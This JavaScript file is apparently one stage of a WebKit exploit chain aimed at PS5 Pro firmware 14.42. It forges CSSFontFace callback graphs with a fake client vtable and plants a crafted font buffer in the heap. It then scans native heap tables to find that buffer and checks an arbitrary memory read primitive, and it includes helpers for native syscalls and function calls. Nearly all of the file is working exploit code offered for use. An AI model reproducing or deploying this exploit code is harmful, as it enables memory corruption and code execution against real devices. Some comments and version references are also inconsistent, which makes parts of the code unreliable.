// Native stage bootstrap for PS5 Pro firmware 14.42.
// Built in elnino-14.42 from the ElNino helper primitives; stages are added and
// verified one milestone at a time. Stage 1 verifies userland arbitrary read.
window.__PS5_FAST_BOOT = true;

// Fast path: original boot is preserved in boot.original.js.
// Set PS5_FAST_BOOT so shared helpers can skip diagnostic-only work.
window.__PS5_FAST_BOOT = true;

// Inlined from src/poc/payload.js to avoid the dynamic load on the boot path.
function poc_syscall(id, args = []) {
  return { rax: id, address: native_context.targets.syscall_wrapper, args: args };
}
function poc_call(address, args = []) {
  return { address: address, args: args };
}
function poc_notify(request) {
  return poc_call(native_context.targets.notify_fn, [0, request, 0xc30, 0]);
}
function poc_run() {
  return [poc_syscall(SYSCALL.lseek, [0x7fffffff, 0x1000, 0])];
}
//#region map
const STAGE_SIZE = 0x20000;
const STAGE_K = 0x300;
const STAGE_MARK = 0x280;
const STAGE_MARK_STRIDE = 0x20;
const CAPTURE_MARK = STAGE_MARK + 2 * STAGE_MARK_STRIDE;
const STAGE_NONCE = 0x2d0;
const STAGE_READ_TEST = 0x8000;
const READ_CHUNK_SIZE = 0x100;
const RESULT_OFF = 0xc000;
const STAGE_GRAPH = 0x2000;
//#endregion

//#region state
let arw_handoff = null;

let read_chunk_size = 16;

let stage_raw = null;
let stage_view = null;
let stage_face = null;
let stage_set = null;
let target_added = false;
let stage_added = false;
let graph_snapshot = null;
let native_context = null;
let restore_cf_clients = null;
//#endregion

//#region fixture
const STAGE_SIGNATURE = [0x53353450, 0x31454754, 0x4b52414d, 0x21524552];

const STAGE_FONT_B64 =
  'AAEAAAAOAIAAAwBgR0RFRgARAAIAAATYAAAAFkdQT1NEdkx1AAAE8AAAACBHU1VCkxWCFgAABRAAAAA2T1MvMnroW/AAAAJgAAAAYGNtYXAADACVAAACwAAAADRnYXNwABgACQAABMgAAAAQZ2x5ZszZhHcAAADsAAAA5GhlYWT0p6kkAAAB+AAAADZoaGVhDksGBQAAAjwAAAAkaG10eAjqAEgAAAIwAAAACmxvY2EAKQByAAAB8AAAAAhtYXhwAGAB4QAAAdAAAAAgbmFtZSNtOqgAAAL0AAABsnBvc3T/wACWAAAEqAAAACAAAgAEAAAFUgWBAAcAFAAAIQMhAyMBMwkBLgMnDgMHAyEEj6H9fqLGAj/ZAjb9rhAdFg8BAg4XHQ+0Ag8BnP5kBYH6fwQCKFJDLQUFLkRSKP4xAAMAqAAABOoFgQAWACEALgAAARQOAiMhESEyHgIVFA4CBx4DATQmIyERITI+AhM0LgIjIREhMj4CBOpUjrxo/cQCAHW4gEMhQ2VDVYNYLv7unJT+vwFBVHRIIFExXIFQ/pwBc0l7WTIBjWuXXywFgSdUgVo7aFU9Dwo6WncCQnJi/kIhPVb9vkNePBz+BBg8ZAAAAQAAAAMBUgBUAIwABQABAAAAAAAAAAAAAAAAAAMAAgAAAAAAKQByAAEAAAABEevKH+a6Xw889QAfCAAAAAAAvxr/gAAAAADPkk3h/mD9kwhnB0gAAAAIAAIAAAAAAAAC7ABEBVYABACoAAAAAQAABz7+TgBDCMD+YP70CGcAAQAAAAAAAAAAAAAAAAAAAAIAAwS4AZAABQAABZoFMwAAARsFmgUzAAAD0QBmAhIIBQILBgQCAgICAgQAAAABAAAAAAAAAAAAAAAAMUFTQwBAAEEAQgXT/lEBMwc+AbIAAAABAAAAAAQ6BYEAAAAgAAIAAAACAAAAAwAAABQAAwABAAAAFAAEACAAAAAEAAQAAQAAAEL//wAAAEH////AAAEAAAAAAAAABwBaAAMAAQQJAAAAwAAAAAMAAQQJAAEAHgDAAAMAAQQJAAIADgDeAAMAAQQJAAMANADsAAMAAQQJAAQAHgDAAAMAAQQJAAUAHAEgAAMAAQQJAAYAHAE8AEMAbwBwAHkAcgBpAGcAaAB0ACAAKABjACkAIAAyADAAMAA3ACAAUgBlAGQAIABIAGEAdAAsACAASQBuAGMALgAgAEEAbABsACAAcgBpAGcAaAB0AHMAIAByAGUAcwBlAHIAdgBlAGQALgAgAEwASQBCAEUAUgBBAFQASQBPAE4AIABpAHMAIABhACAAdAByAGEAZABlAG0AYQByAGsAIABvAGYAIABSAGUAZAAgAEgAYQB0ACwAIABJAG4AYwAuAEwAaQBiAGUAcgBhAHQAaQBvAG4AIABTAGEAbgBzAFIAZQBnAHUAbABhAHIAQQBzAGMAZQBuAGQAZQByACAALQAgAEwAaQBiAGUAcgBhAHQAaQBvAG4AIABTAGEAbgBzAFYAZQByAHMAaQBvAG4AIAAxAC4AMAA3AC4ANABMAGkAYgBlAHIAYQB0AGkAbwBuAFMAYQBuAHMAAAADAAAAAAAA/70AlgAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAwAIAAIAEQAB//8AAwABAAAADAAAAAAAAAABAAEAAgABAAEAAAABAAAACgAcAB4AAURGTFQACAAEAAAAAP//AAAAAAAAAAEAAAAKADIANAAEREZMVAAaY3lybAAkZ3JlawAkbGF0bgAkAAQAAAAA//8AAAAAAAAAAAAAAAA=';
//#endregion

//#region view
function read_memory(address, length, label) {
  if (!arw_handoff) throw new Error('ARW handoff is not ready');

  const addr = to_number(address);
  const size = to_number(length);
  if (addr <= 0) throw new RangeError('invalid read address');
  if (size <= 0 || size > 0x10000) throw new RangeError('invalid read length: ' + length);

  const snapshot = snapshot_carrier();
  let decoded = null;
  try {
    pack_read_graph(arw_handoff.backing, addr, size);
    const before = snapshot_carrier();
    decoded = decode_css_string(String(target.display));
    const after = snapshot_carrier();
    if (!decoded || decoded.length !== size) throw new Error(label + '_DECODE_' + (decoded ? decoded.length : -1));
    if (!only_packed_v_cached_bit_changed(before, after)) throw new Error(label + '_CACHE_TRANSITION');
  } finally {
    restore_carrier(snapshot);
  }
  if (!carrier_matches(snapshot)) throw new Error(label + '_RESTORE');
  return decoded;
}

function read_pointer(address, label) {
  return read_qword(read_memory(address, 8, label), 0);
}

function stage_write32(view, offset, value) {
  view.setUint32(offset, value >>> 0, true);
}

function stage_write64(view, offset, value) {
  const packed = BigInt.asUintN(64, to_bigint(value));
  stage_write32(view, offset, Number(packed & 0xffffffffn));
  stage_write32(view, offset + 4, Number(packed >> 32n));
}
//#endregion

//#region graph
function pack_callback_graph(base, property_pointer, module, callable) {
  for (let i = 0; i < 192; ++i) {
    winner_view[i] = 0;
  }
  const client = base + 0x18;
  const outer_bucket = base + 0x3c;
  const wrapper = base + 0x80;
  const observer_bucket = base + 0xa8;
  const observer_impl = base + 0xb0;
  put32(winner_view, 0, 0x100);
  put64(winner_view, 8, property_pointer);
  put64(winner_view, 16, 0);
  put64(winner_view, 0x18, module + impl.wk_fake_client_vtable);
  put64(winner_view, 0x28, 0x100);
  put32(winner_view, 0x30, 1);
  put32(winner_view, 0x34, 0);
  put32(winner_view, 0x38, 1);
  put64(winner_view, 0x3c, wrapper);
  put64(winner_view, 0x50, 0);
  put64(winner_view, 0x58, outer_bucket);
  put32(winner_view, 0x60, 0);
  put32(winner_view, 0x64, 512);
  put64(winner_view, 0x70, observer_bucket);
  put32(winner_view, 0x78, 0);
  put32(winner_view, 0x7c, 512);
  put64(winner_view, 0x80, 0x100);
  put64(winner_view, 0x88, client);
  put32(winner_view, 0x98, 0);
  put32(winner_view, 0x9c, 1);
  put32(winner_view, 0xa0, 0);
  put32(winner_view, 0xa4, 1);
  put64(winner_view, 0xa8, observer_impl);
  put64(winner_view, 0xb0, callable - 1);
  put64(winner_view, 0xb8, observer_bucket);
}

// Same callback graph as pack_callback_graph, written into the stage ArrayBuffer at
// stage_offset. The fontRanges entry has no writable alias to the CSSFontFace object, so the
// graph lives in the stage (real memory via stage_view) and CF+0x58 is redirected to it.
function pack_callback_graph_stage(stage_offset, base, property_pointer, module, callable) {
  for (let i = 0; i < 192; ++i) stage_view.setUint8(stage_offset + i, 0);
  const W32 = (off, v) => stage_write32(stage_view, stage_offset + off, v);
  const W64 = (off, v) => stage_write64(stage_view, stage_offset + off, v);
  const client = base + 0x18;
  const outer_bucket = base + 0x3c;
  const wrapper = base + 0x80;
  const observer_bucket = base + 0xa8;
  const observer_impl = base + 0xb0;
  W32(0, 0x100);
  W64(8, property_pointer);
  W64(0x10, 0);
  W64(0x18, module + impl.wk_fake_client_vtable);
  if (impl.firmware === '14.40') W64(0x20, wrapper);
  W64(0x28, 0x100);
  W32(0x30, 1);
  W32(0x34, 0);
  W32(0x38, 1);
  W64(0x3c, wrapper);
  W64(0x50, 0);
  W64(0x58, outer_bucket);
  W32(0x60, 0);
  W32(0x64, 512);
  W64(0x70, observer_bucket);
  W32(0x78, 0);
  W32(0x7c, 512);
  W64(0x80, 0x100);
  W64(0x88, client);
  W32(0x98, 0);
  W32(0x9c, 1);
  W32(0xa0, 0);
  W32(0xa4, 1);
  W64(0xa8, observer_impl);
  W64(0xb0, callable - 1);
  W64(0xb8, observer_bucket);
}
//#endregion

//#region locate
function locate_stage(module, consumer_table, target_backing) {
  const header = read_memory(consumer_table - 16, 16, 'CLIENT_TABLE_HEADER');
  const key_count = read_uint32(header, 4);
  const table_size = read_uint32(header, 12);
  if (key_count < 1 || key_count > 8 || table_size < 2 || table_size > 256 || table_size & (table_size - 1)) throw new Error('CLIENT_TABLE_META');

  const buckets = read_memory(consumer_table, table_size * 8, 'CLIENT_TABLE_BUCKETS');
  let set_object = 0;
  let stage_face_native = 0;
  let stage_backing_found = 0;
  let fallback_set = 0;
  let fallback_face = 0;
  let candidate_vptr = 0;
  const expected_signature = stage_raw.slice(0x300, 0x310);
  const diag = [];

  function try_face(candidate_set, face) {
    if (!is_heap_pointer(face)) return 0;
    const sv = read_memory(face + 0x48, 16, 'STAGE_SOURCES_VECTOR_CAND');
    const sp = read_qword(sv, 0);
    const ss = read_uint32(sv, 12);
    if (!is_heap_pointer(sp) || ss < 1) return 0;
    const source = read_pointer(sp, 'STAGE_SOURCE0_CAND');
    if (!is_heap_pointer(source)) return 0;
    const native_view = read_pointer(source + 0x30, 'STAGE_VIEW_CAND');
    if (!is_heap_pointer(native_view)) return 0;
    const vm = read_memory(native_view + 0x10, 16, 'STAGE_VIEW_META_CAND');
    const bl = read_qword(vm, 0);
    const sb = read_qword(vm, 8);
    if (bl !== stage_raw.byteLength || !is_heap_pointer(sb)) return 0;
    const sig = read_memory(sb + 0x300, 16, 'STAGE_SIGNATURE_CAND');
    if (!bytes_equal(sig, expected_signature)) return 0;
    set_object = candidate_set;
    stage_face_native = face;
    stage_backing_found = sb;
    return sb;
  }

  for (let i = 0; i < table_size && !set_object; ++i) {
    const bucket_impl = read_qword(buckets, i * 8);
    if (!is_heap_pointer(bucket_impl)) continue;
    const candidate = read_pointer(bucket_impl + 8, 'CLIENT_SET_PTR');
    if (!is_heap_pointer(candidate)) continue;
    candidate_vptr = read_pointer(candidate, 'CLIENT_SET_VPTR');
    if (diag.length < 8) diag.push(`i${i}:set=0x${hex64(candidate)}:vptr=0x${hex64(candidate_vptr)}`);
    // Only CSSFontFaceSet clients have the faces vector at +0x18; FontFace wrappers are also
    // clients but their +0x18 is unrelated. Use the measured 14.20 CSSFontFaceSet vtable.
    if (candidate_vptr !== module + impl.wk_fake_client_vtable) continue;

    const vector = read_memory(candidate + 0x18, 16, 'CLIENT_SET_FACES_VECTOR');
    const faces_buffer = read_qword(vector, 0);
    const capacity = read_uint32(vector, 8);
    const size = read_uint32(vector, 12);
    if (diag.length < 8) diag.push(`i${i}:vec=0x${hex64(faces_buffer)}:cap=${capacity}:sz=${size}`);
    if (!is_heap_pointer(faces_buffer) || size < 1 || size > 64) continue;

    const scan_count = Math.min(size, 24);
    const faces = read_memory(faces_buffer, scan_count * 8, 'CLIENT_SET_FACE_LIST');
    let found = 0;
    for (let fi = 0; fi < scan_count && !found; ++fi) {
      const face = read_qword(faces, fi * 8);
      if (!is_heap_pointer(face)) continue;
      if (face === target_backing) {
        if (!fallback_set) fallback_set = candidate;
        if (!fallback_face && scan_count > 1) {
          const other = read_qword(faces, ((fi + 1) % scan_count) * 8);
          if (is_heap_pointer(other) && other !== target_backing) fallback_face = other;
        }
        continue;
      }
      if (try_face(candidate, face)) {
        found = 1;
        break;
      }
      if (!fallback_set) {
        fallback_set = candidate;
        fallback_face = face;
      }
    }
    if (found) break;
  }

  if (!set_object && fallback_set) {
    set_object = fallback_set;
    stage_face_native = fallback_face;
  }
  if (!set_object) {
    if (diag.length) {
      beacon('LOCATE-FAIL', diag.join('|'));
      flush_beacons();
    }
    throw new Error('SET_CLIENT_NOT_FOUND');
  }
  if (!is_heap_pointer(stage_face_native)) throw new Error('STAGE_FACE_MISSING');

  const sources_vector = read_memory(stage_face_native + 0x48, 16, 'STAGE_SOURCES_VECTOR');
  const sources = read_qword(sources_vector, 0);
  const sources_size = read_uint32(sources_vector, 12);
  if (!is_heap_pointer(sources) || sources_size < 1) throw new Error('STAGE_SOURCES');

  const source = read_pointer(sources, 'STAGE_SOURCE0');
  if (!is_heap_pointer(source)) throw new Error('STAGE_SOURCE0_SHAPE');

  const native_view = read_pointer(source + 0x30, 'STAGE_VIEW');
  if (!is_heap_pointer(native_view)) throw new Error('STAGE_VIEW_SHAPE');

  const view_meta = read_memory(native_view + 0x10, 16, 'STAGE_VIEW_META');
  const byte_length = read_qword(view_meta, 0);
  const stage_backing = read_qword(view_meta, 8);
  if (byte_length !== stage_raw.byteLength || !is_heap_pointer(stage_backing)) throw new Error('STAGE_VIEW_META_SHAPE');

  const signature = read_memory(stage_backing + 0x300, 16, 'STAGE_SIGNATURE');
  const expected = stage_raw.slice(0x300, 0x310);
  if (!bytes_equal(signature, expected)) throw new Error('STAGE_SIGNATURE_MISMATCH');

  return { set_object, face: stage_face_native, backing: stage_backing };
}
//#endregion
function read_client_module() {
  const client_bytes = read_memory(arw_handoff.weak_face, 32, 'FONTFACE_CLIENT32');
  const client_address_point = read_qword(client_bytes, 0);
  const read_backing = read_qword(client_bytes, 16);
  const read_promise = read_qword(client_bytes, 24);
  const module = client_address_point - impl.wk_client_ap;
  if (!is_module_base(module) || read_backing !== arw_handoff.backing || read_promise !== arw_handoff.loaded_promise)
    throw new Error('FONTFACE_CLIENT_SHAPE');
  return module;
}

//#region stage helpers
function disarm_stage() {
  if (!stage_view || !native_context) return;
  stage_write64(stage_view, STAGE_K + 8, 0);
  stage_write64(stage_view, STAGE_K + 16, native_context.targets.ret);
}

function assert_handoff(handoff) {
  if (!handoff || typeof handoff !== 'object') throw new TypeError('invalid ARW handoff');

  const fields = ['backing', 'weak_face', 'loaded_promise', 'packed_properties', 'family_name', 'properties_context'];
  for (const field of fields) {
    if (handoff[field] === undefined || handoff[field] === null) throw new TypeError('missing ARW handoff field: ' + field);
  }
  if (!Number.isSafeInteger(handoff.backing) || handoff.backing <= 0) throw new TypeError('invalid stage backing');
}
//#endregion

//#region userland proof
async function boot_native_stage(handoff) {
  assert_handoff(handoff);
  arw_handoff = handoff;
  native_context = null;
  stage_raw = null;
  stage_view = null;
  stage_face = null;
  stage_set = font_sets[1];
  target_added = false;
  stage_added = false;
  graph_snapshot = null;
  restore_cf_clients = () => {};

  try {
    const module = read_client_module();
    logger.info('Module base located: 0x' + hex64(module));

    const font_binary = atob(STAGE_FONT_B64);
    if (font_binary.length === 0 || font_binary.length > STAGE_SIZE) throw new Error('STAGE_FIXTURE_LENGTH');
    stage_raw = new Uint8Array(STAGE_SIZE);
    for (let i = 0; i < font_binary.length; ++i) stage_raw[i] = font_binary.charCodeAt(i) & 255;
    if (stage_raw[0] !== 0 || stage_raw[1] !== 1 || stage_raw[2] !== 0 || stage_raw[3] !== 0) throw new Error('STAGE_FIXTURE');
    stage_view = new DataView(stage_raw.buffer);
    for (let sig_index = 0; sig_index < STAGE_SIGNATURE.length; sig_index++) {
      stage_write32(stage_view, STAGE_K + sig_index * 4, STAGE_SIGNATURE[sig_index]);
    }
    const nonce = (((Date.now() ^ Math.floor(Math.random() * 0x7fffffff)) >>> 0) | 1) >>> 0;
    stage_write32(stage_view, STAGE_NONCE, nonce);

    stage_face = new FontFace('s14_stage', stage_raw.buffer, { style: 'normal', weight: '400' });
    stage_set.add(stage_face);
    stage_added = stage_set.has(stage_face) === true;
    if (!stage_added) throw new Error('STAGE_SET_ADD');

    arw_handoff.properties_context.setLineDash(FAKE_PROPERTIES);
    configure_map_face(arw_handoff.packed_properties);
    target.family = arw_handoff.family_name;
    if (String(target.family) !== arw_handoff.family_name) throw new Error('STAGE_TARGET_FAMILY');
    stage_set.add(target);
    target_added = stage_set.has(target) === true;
    if (!target_added) throw new Error('STAGE_TARGET_ADD');

    const consumer_table = read_qword(winner_view, TABLE_OFFSET);
    const consumer_op = read_uint32(winner_view, OP_COUNT_OFFSET);
    const consumer_max = read_uint32(winner_view, MAX_OP_OFFSET);
    if (!is_heap_pointer(consumer_table) || consumer_op !== 1 || consumer_max !== 512) throw new Error('STAGE_CONSUMER_META');

    const stage = locate_stage(module, consumer_table, arw_handoff.backing);
    logger.info('Stage buffer located: 0x' + hex64(stage.backing));

    const seen = read_uint32(read_memory(stage.backing + STAGE_NONCE, 4, 'STAGE_ALIAS'), 0);
    if (seen !== nonce) throw new Error('STAGE_ALIAS');
    logger.info('Arbitrary read nonce check passed.');

    const pattern = new Uint8Array(READ_CHUNK_SIZE);
    for (let i = 0; i < pattern.length; i++) {
      pattern[i] = (i * 7 + 3) & 0xff || 0xff;
      stage_view.setUint8(STAGE_READ_TEST + i, pattern[i]);
    }
    const chunk = read_memory(stage.backing + STAGE_READ_TEST, READ_CHUNK_SIZE, 'READ_CHUNK');
    if (chunk.length !== READ_CHUNK_SIZE) throw new Error('READ_CHUNK_LENGTH');
    for (let i = 0; i < pattern.length; i++) {
      if (chunk[i] !== pattern[i]) throw new Error('READ_CHUNK_MISMATCH_' + i);
    }
    read_chunk_size = READ_CHUNK_SIZE;

    if (stage_set.delete(target) !== true || stage_set.has(target)) throw new Error('STAGE_TARGET_DETACH');
    target_added = false;
    if (stage_set.delete(stage_face) !== true || stage_set.has(stage_face)) throw new Error('STAGE_FACE_DETACH');
    stage_added = false;
    arw_handoff.properties_context.setLineDash(DASH);
    try { delete FontFace.prototype.then; } catch (ignore_then) {}

    logger.info('256-byte readback matched byte-for-byte.');
    logger.info('USERLAND_RW_OK — userland R/W verified on PS5 Pro 14.42.');
    verdict('USERLAND_RW_OK', 'pass');
  } catch (error) {
    try { arw_handoff.properties_context.setLineDash(DASH); } catch (ignore_dash) {}
    if (target_added) { try { stage_set.delete(target); } catch (ignore_t) {} target_added = false; }
    if (stage_added) { try { stage_set.delete(stage_face); } catch (ignore_s) {} stage_added = false; }
    try { delete FontFace.prototype.then; } catch (ignore_then) {}
    const msg = String((error && error.message) || error).slice(0, 80).replace(/[^A-Za-z0-9_]/g, '_');
    logger.error('Userland R/W verification failed: ' + msg);
    verdict('USERLAND_FAIL_' + msg.slice(0, 40), 'fail');
  }
}
//#endregion
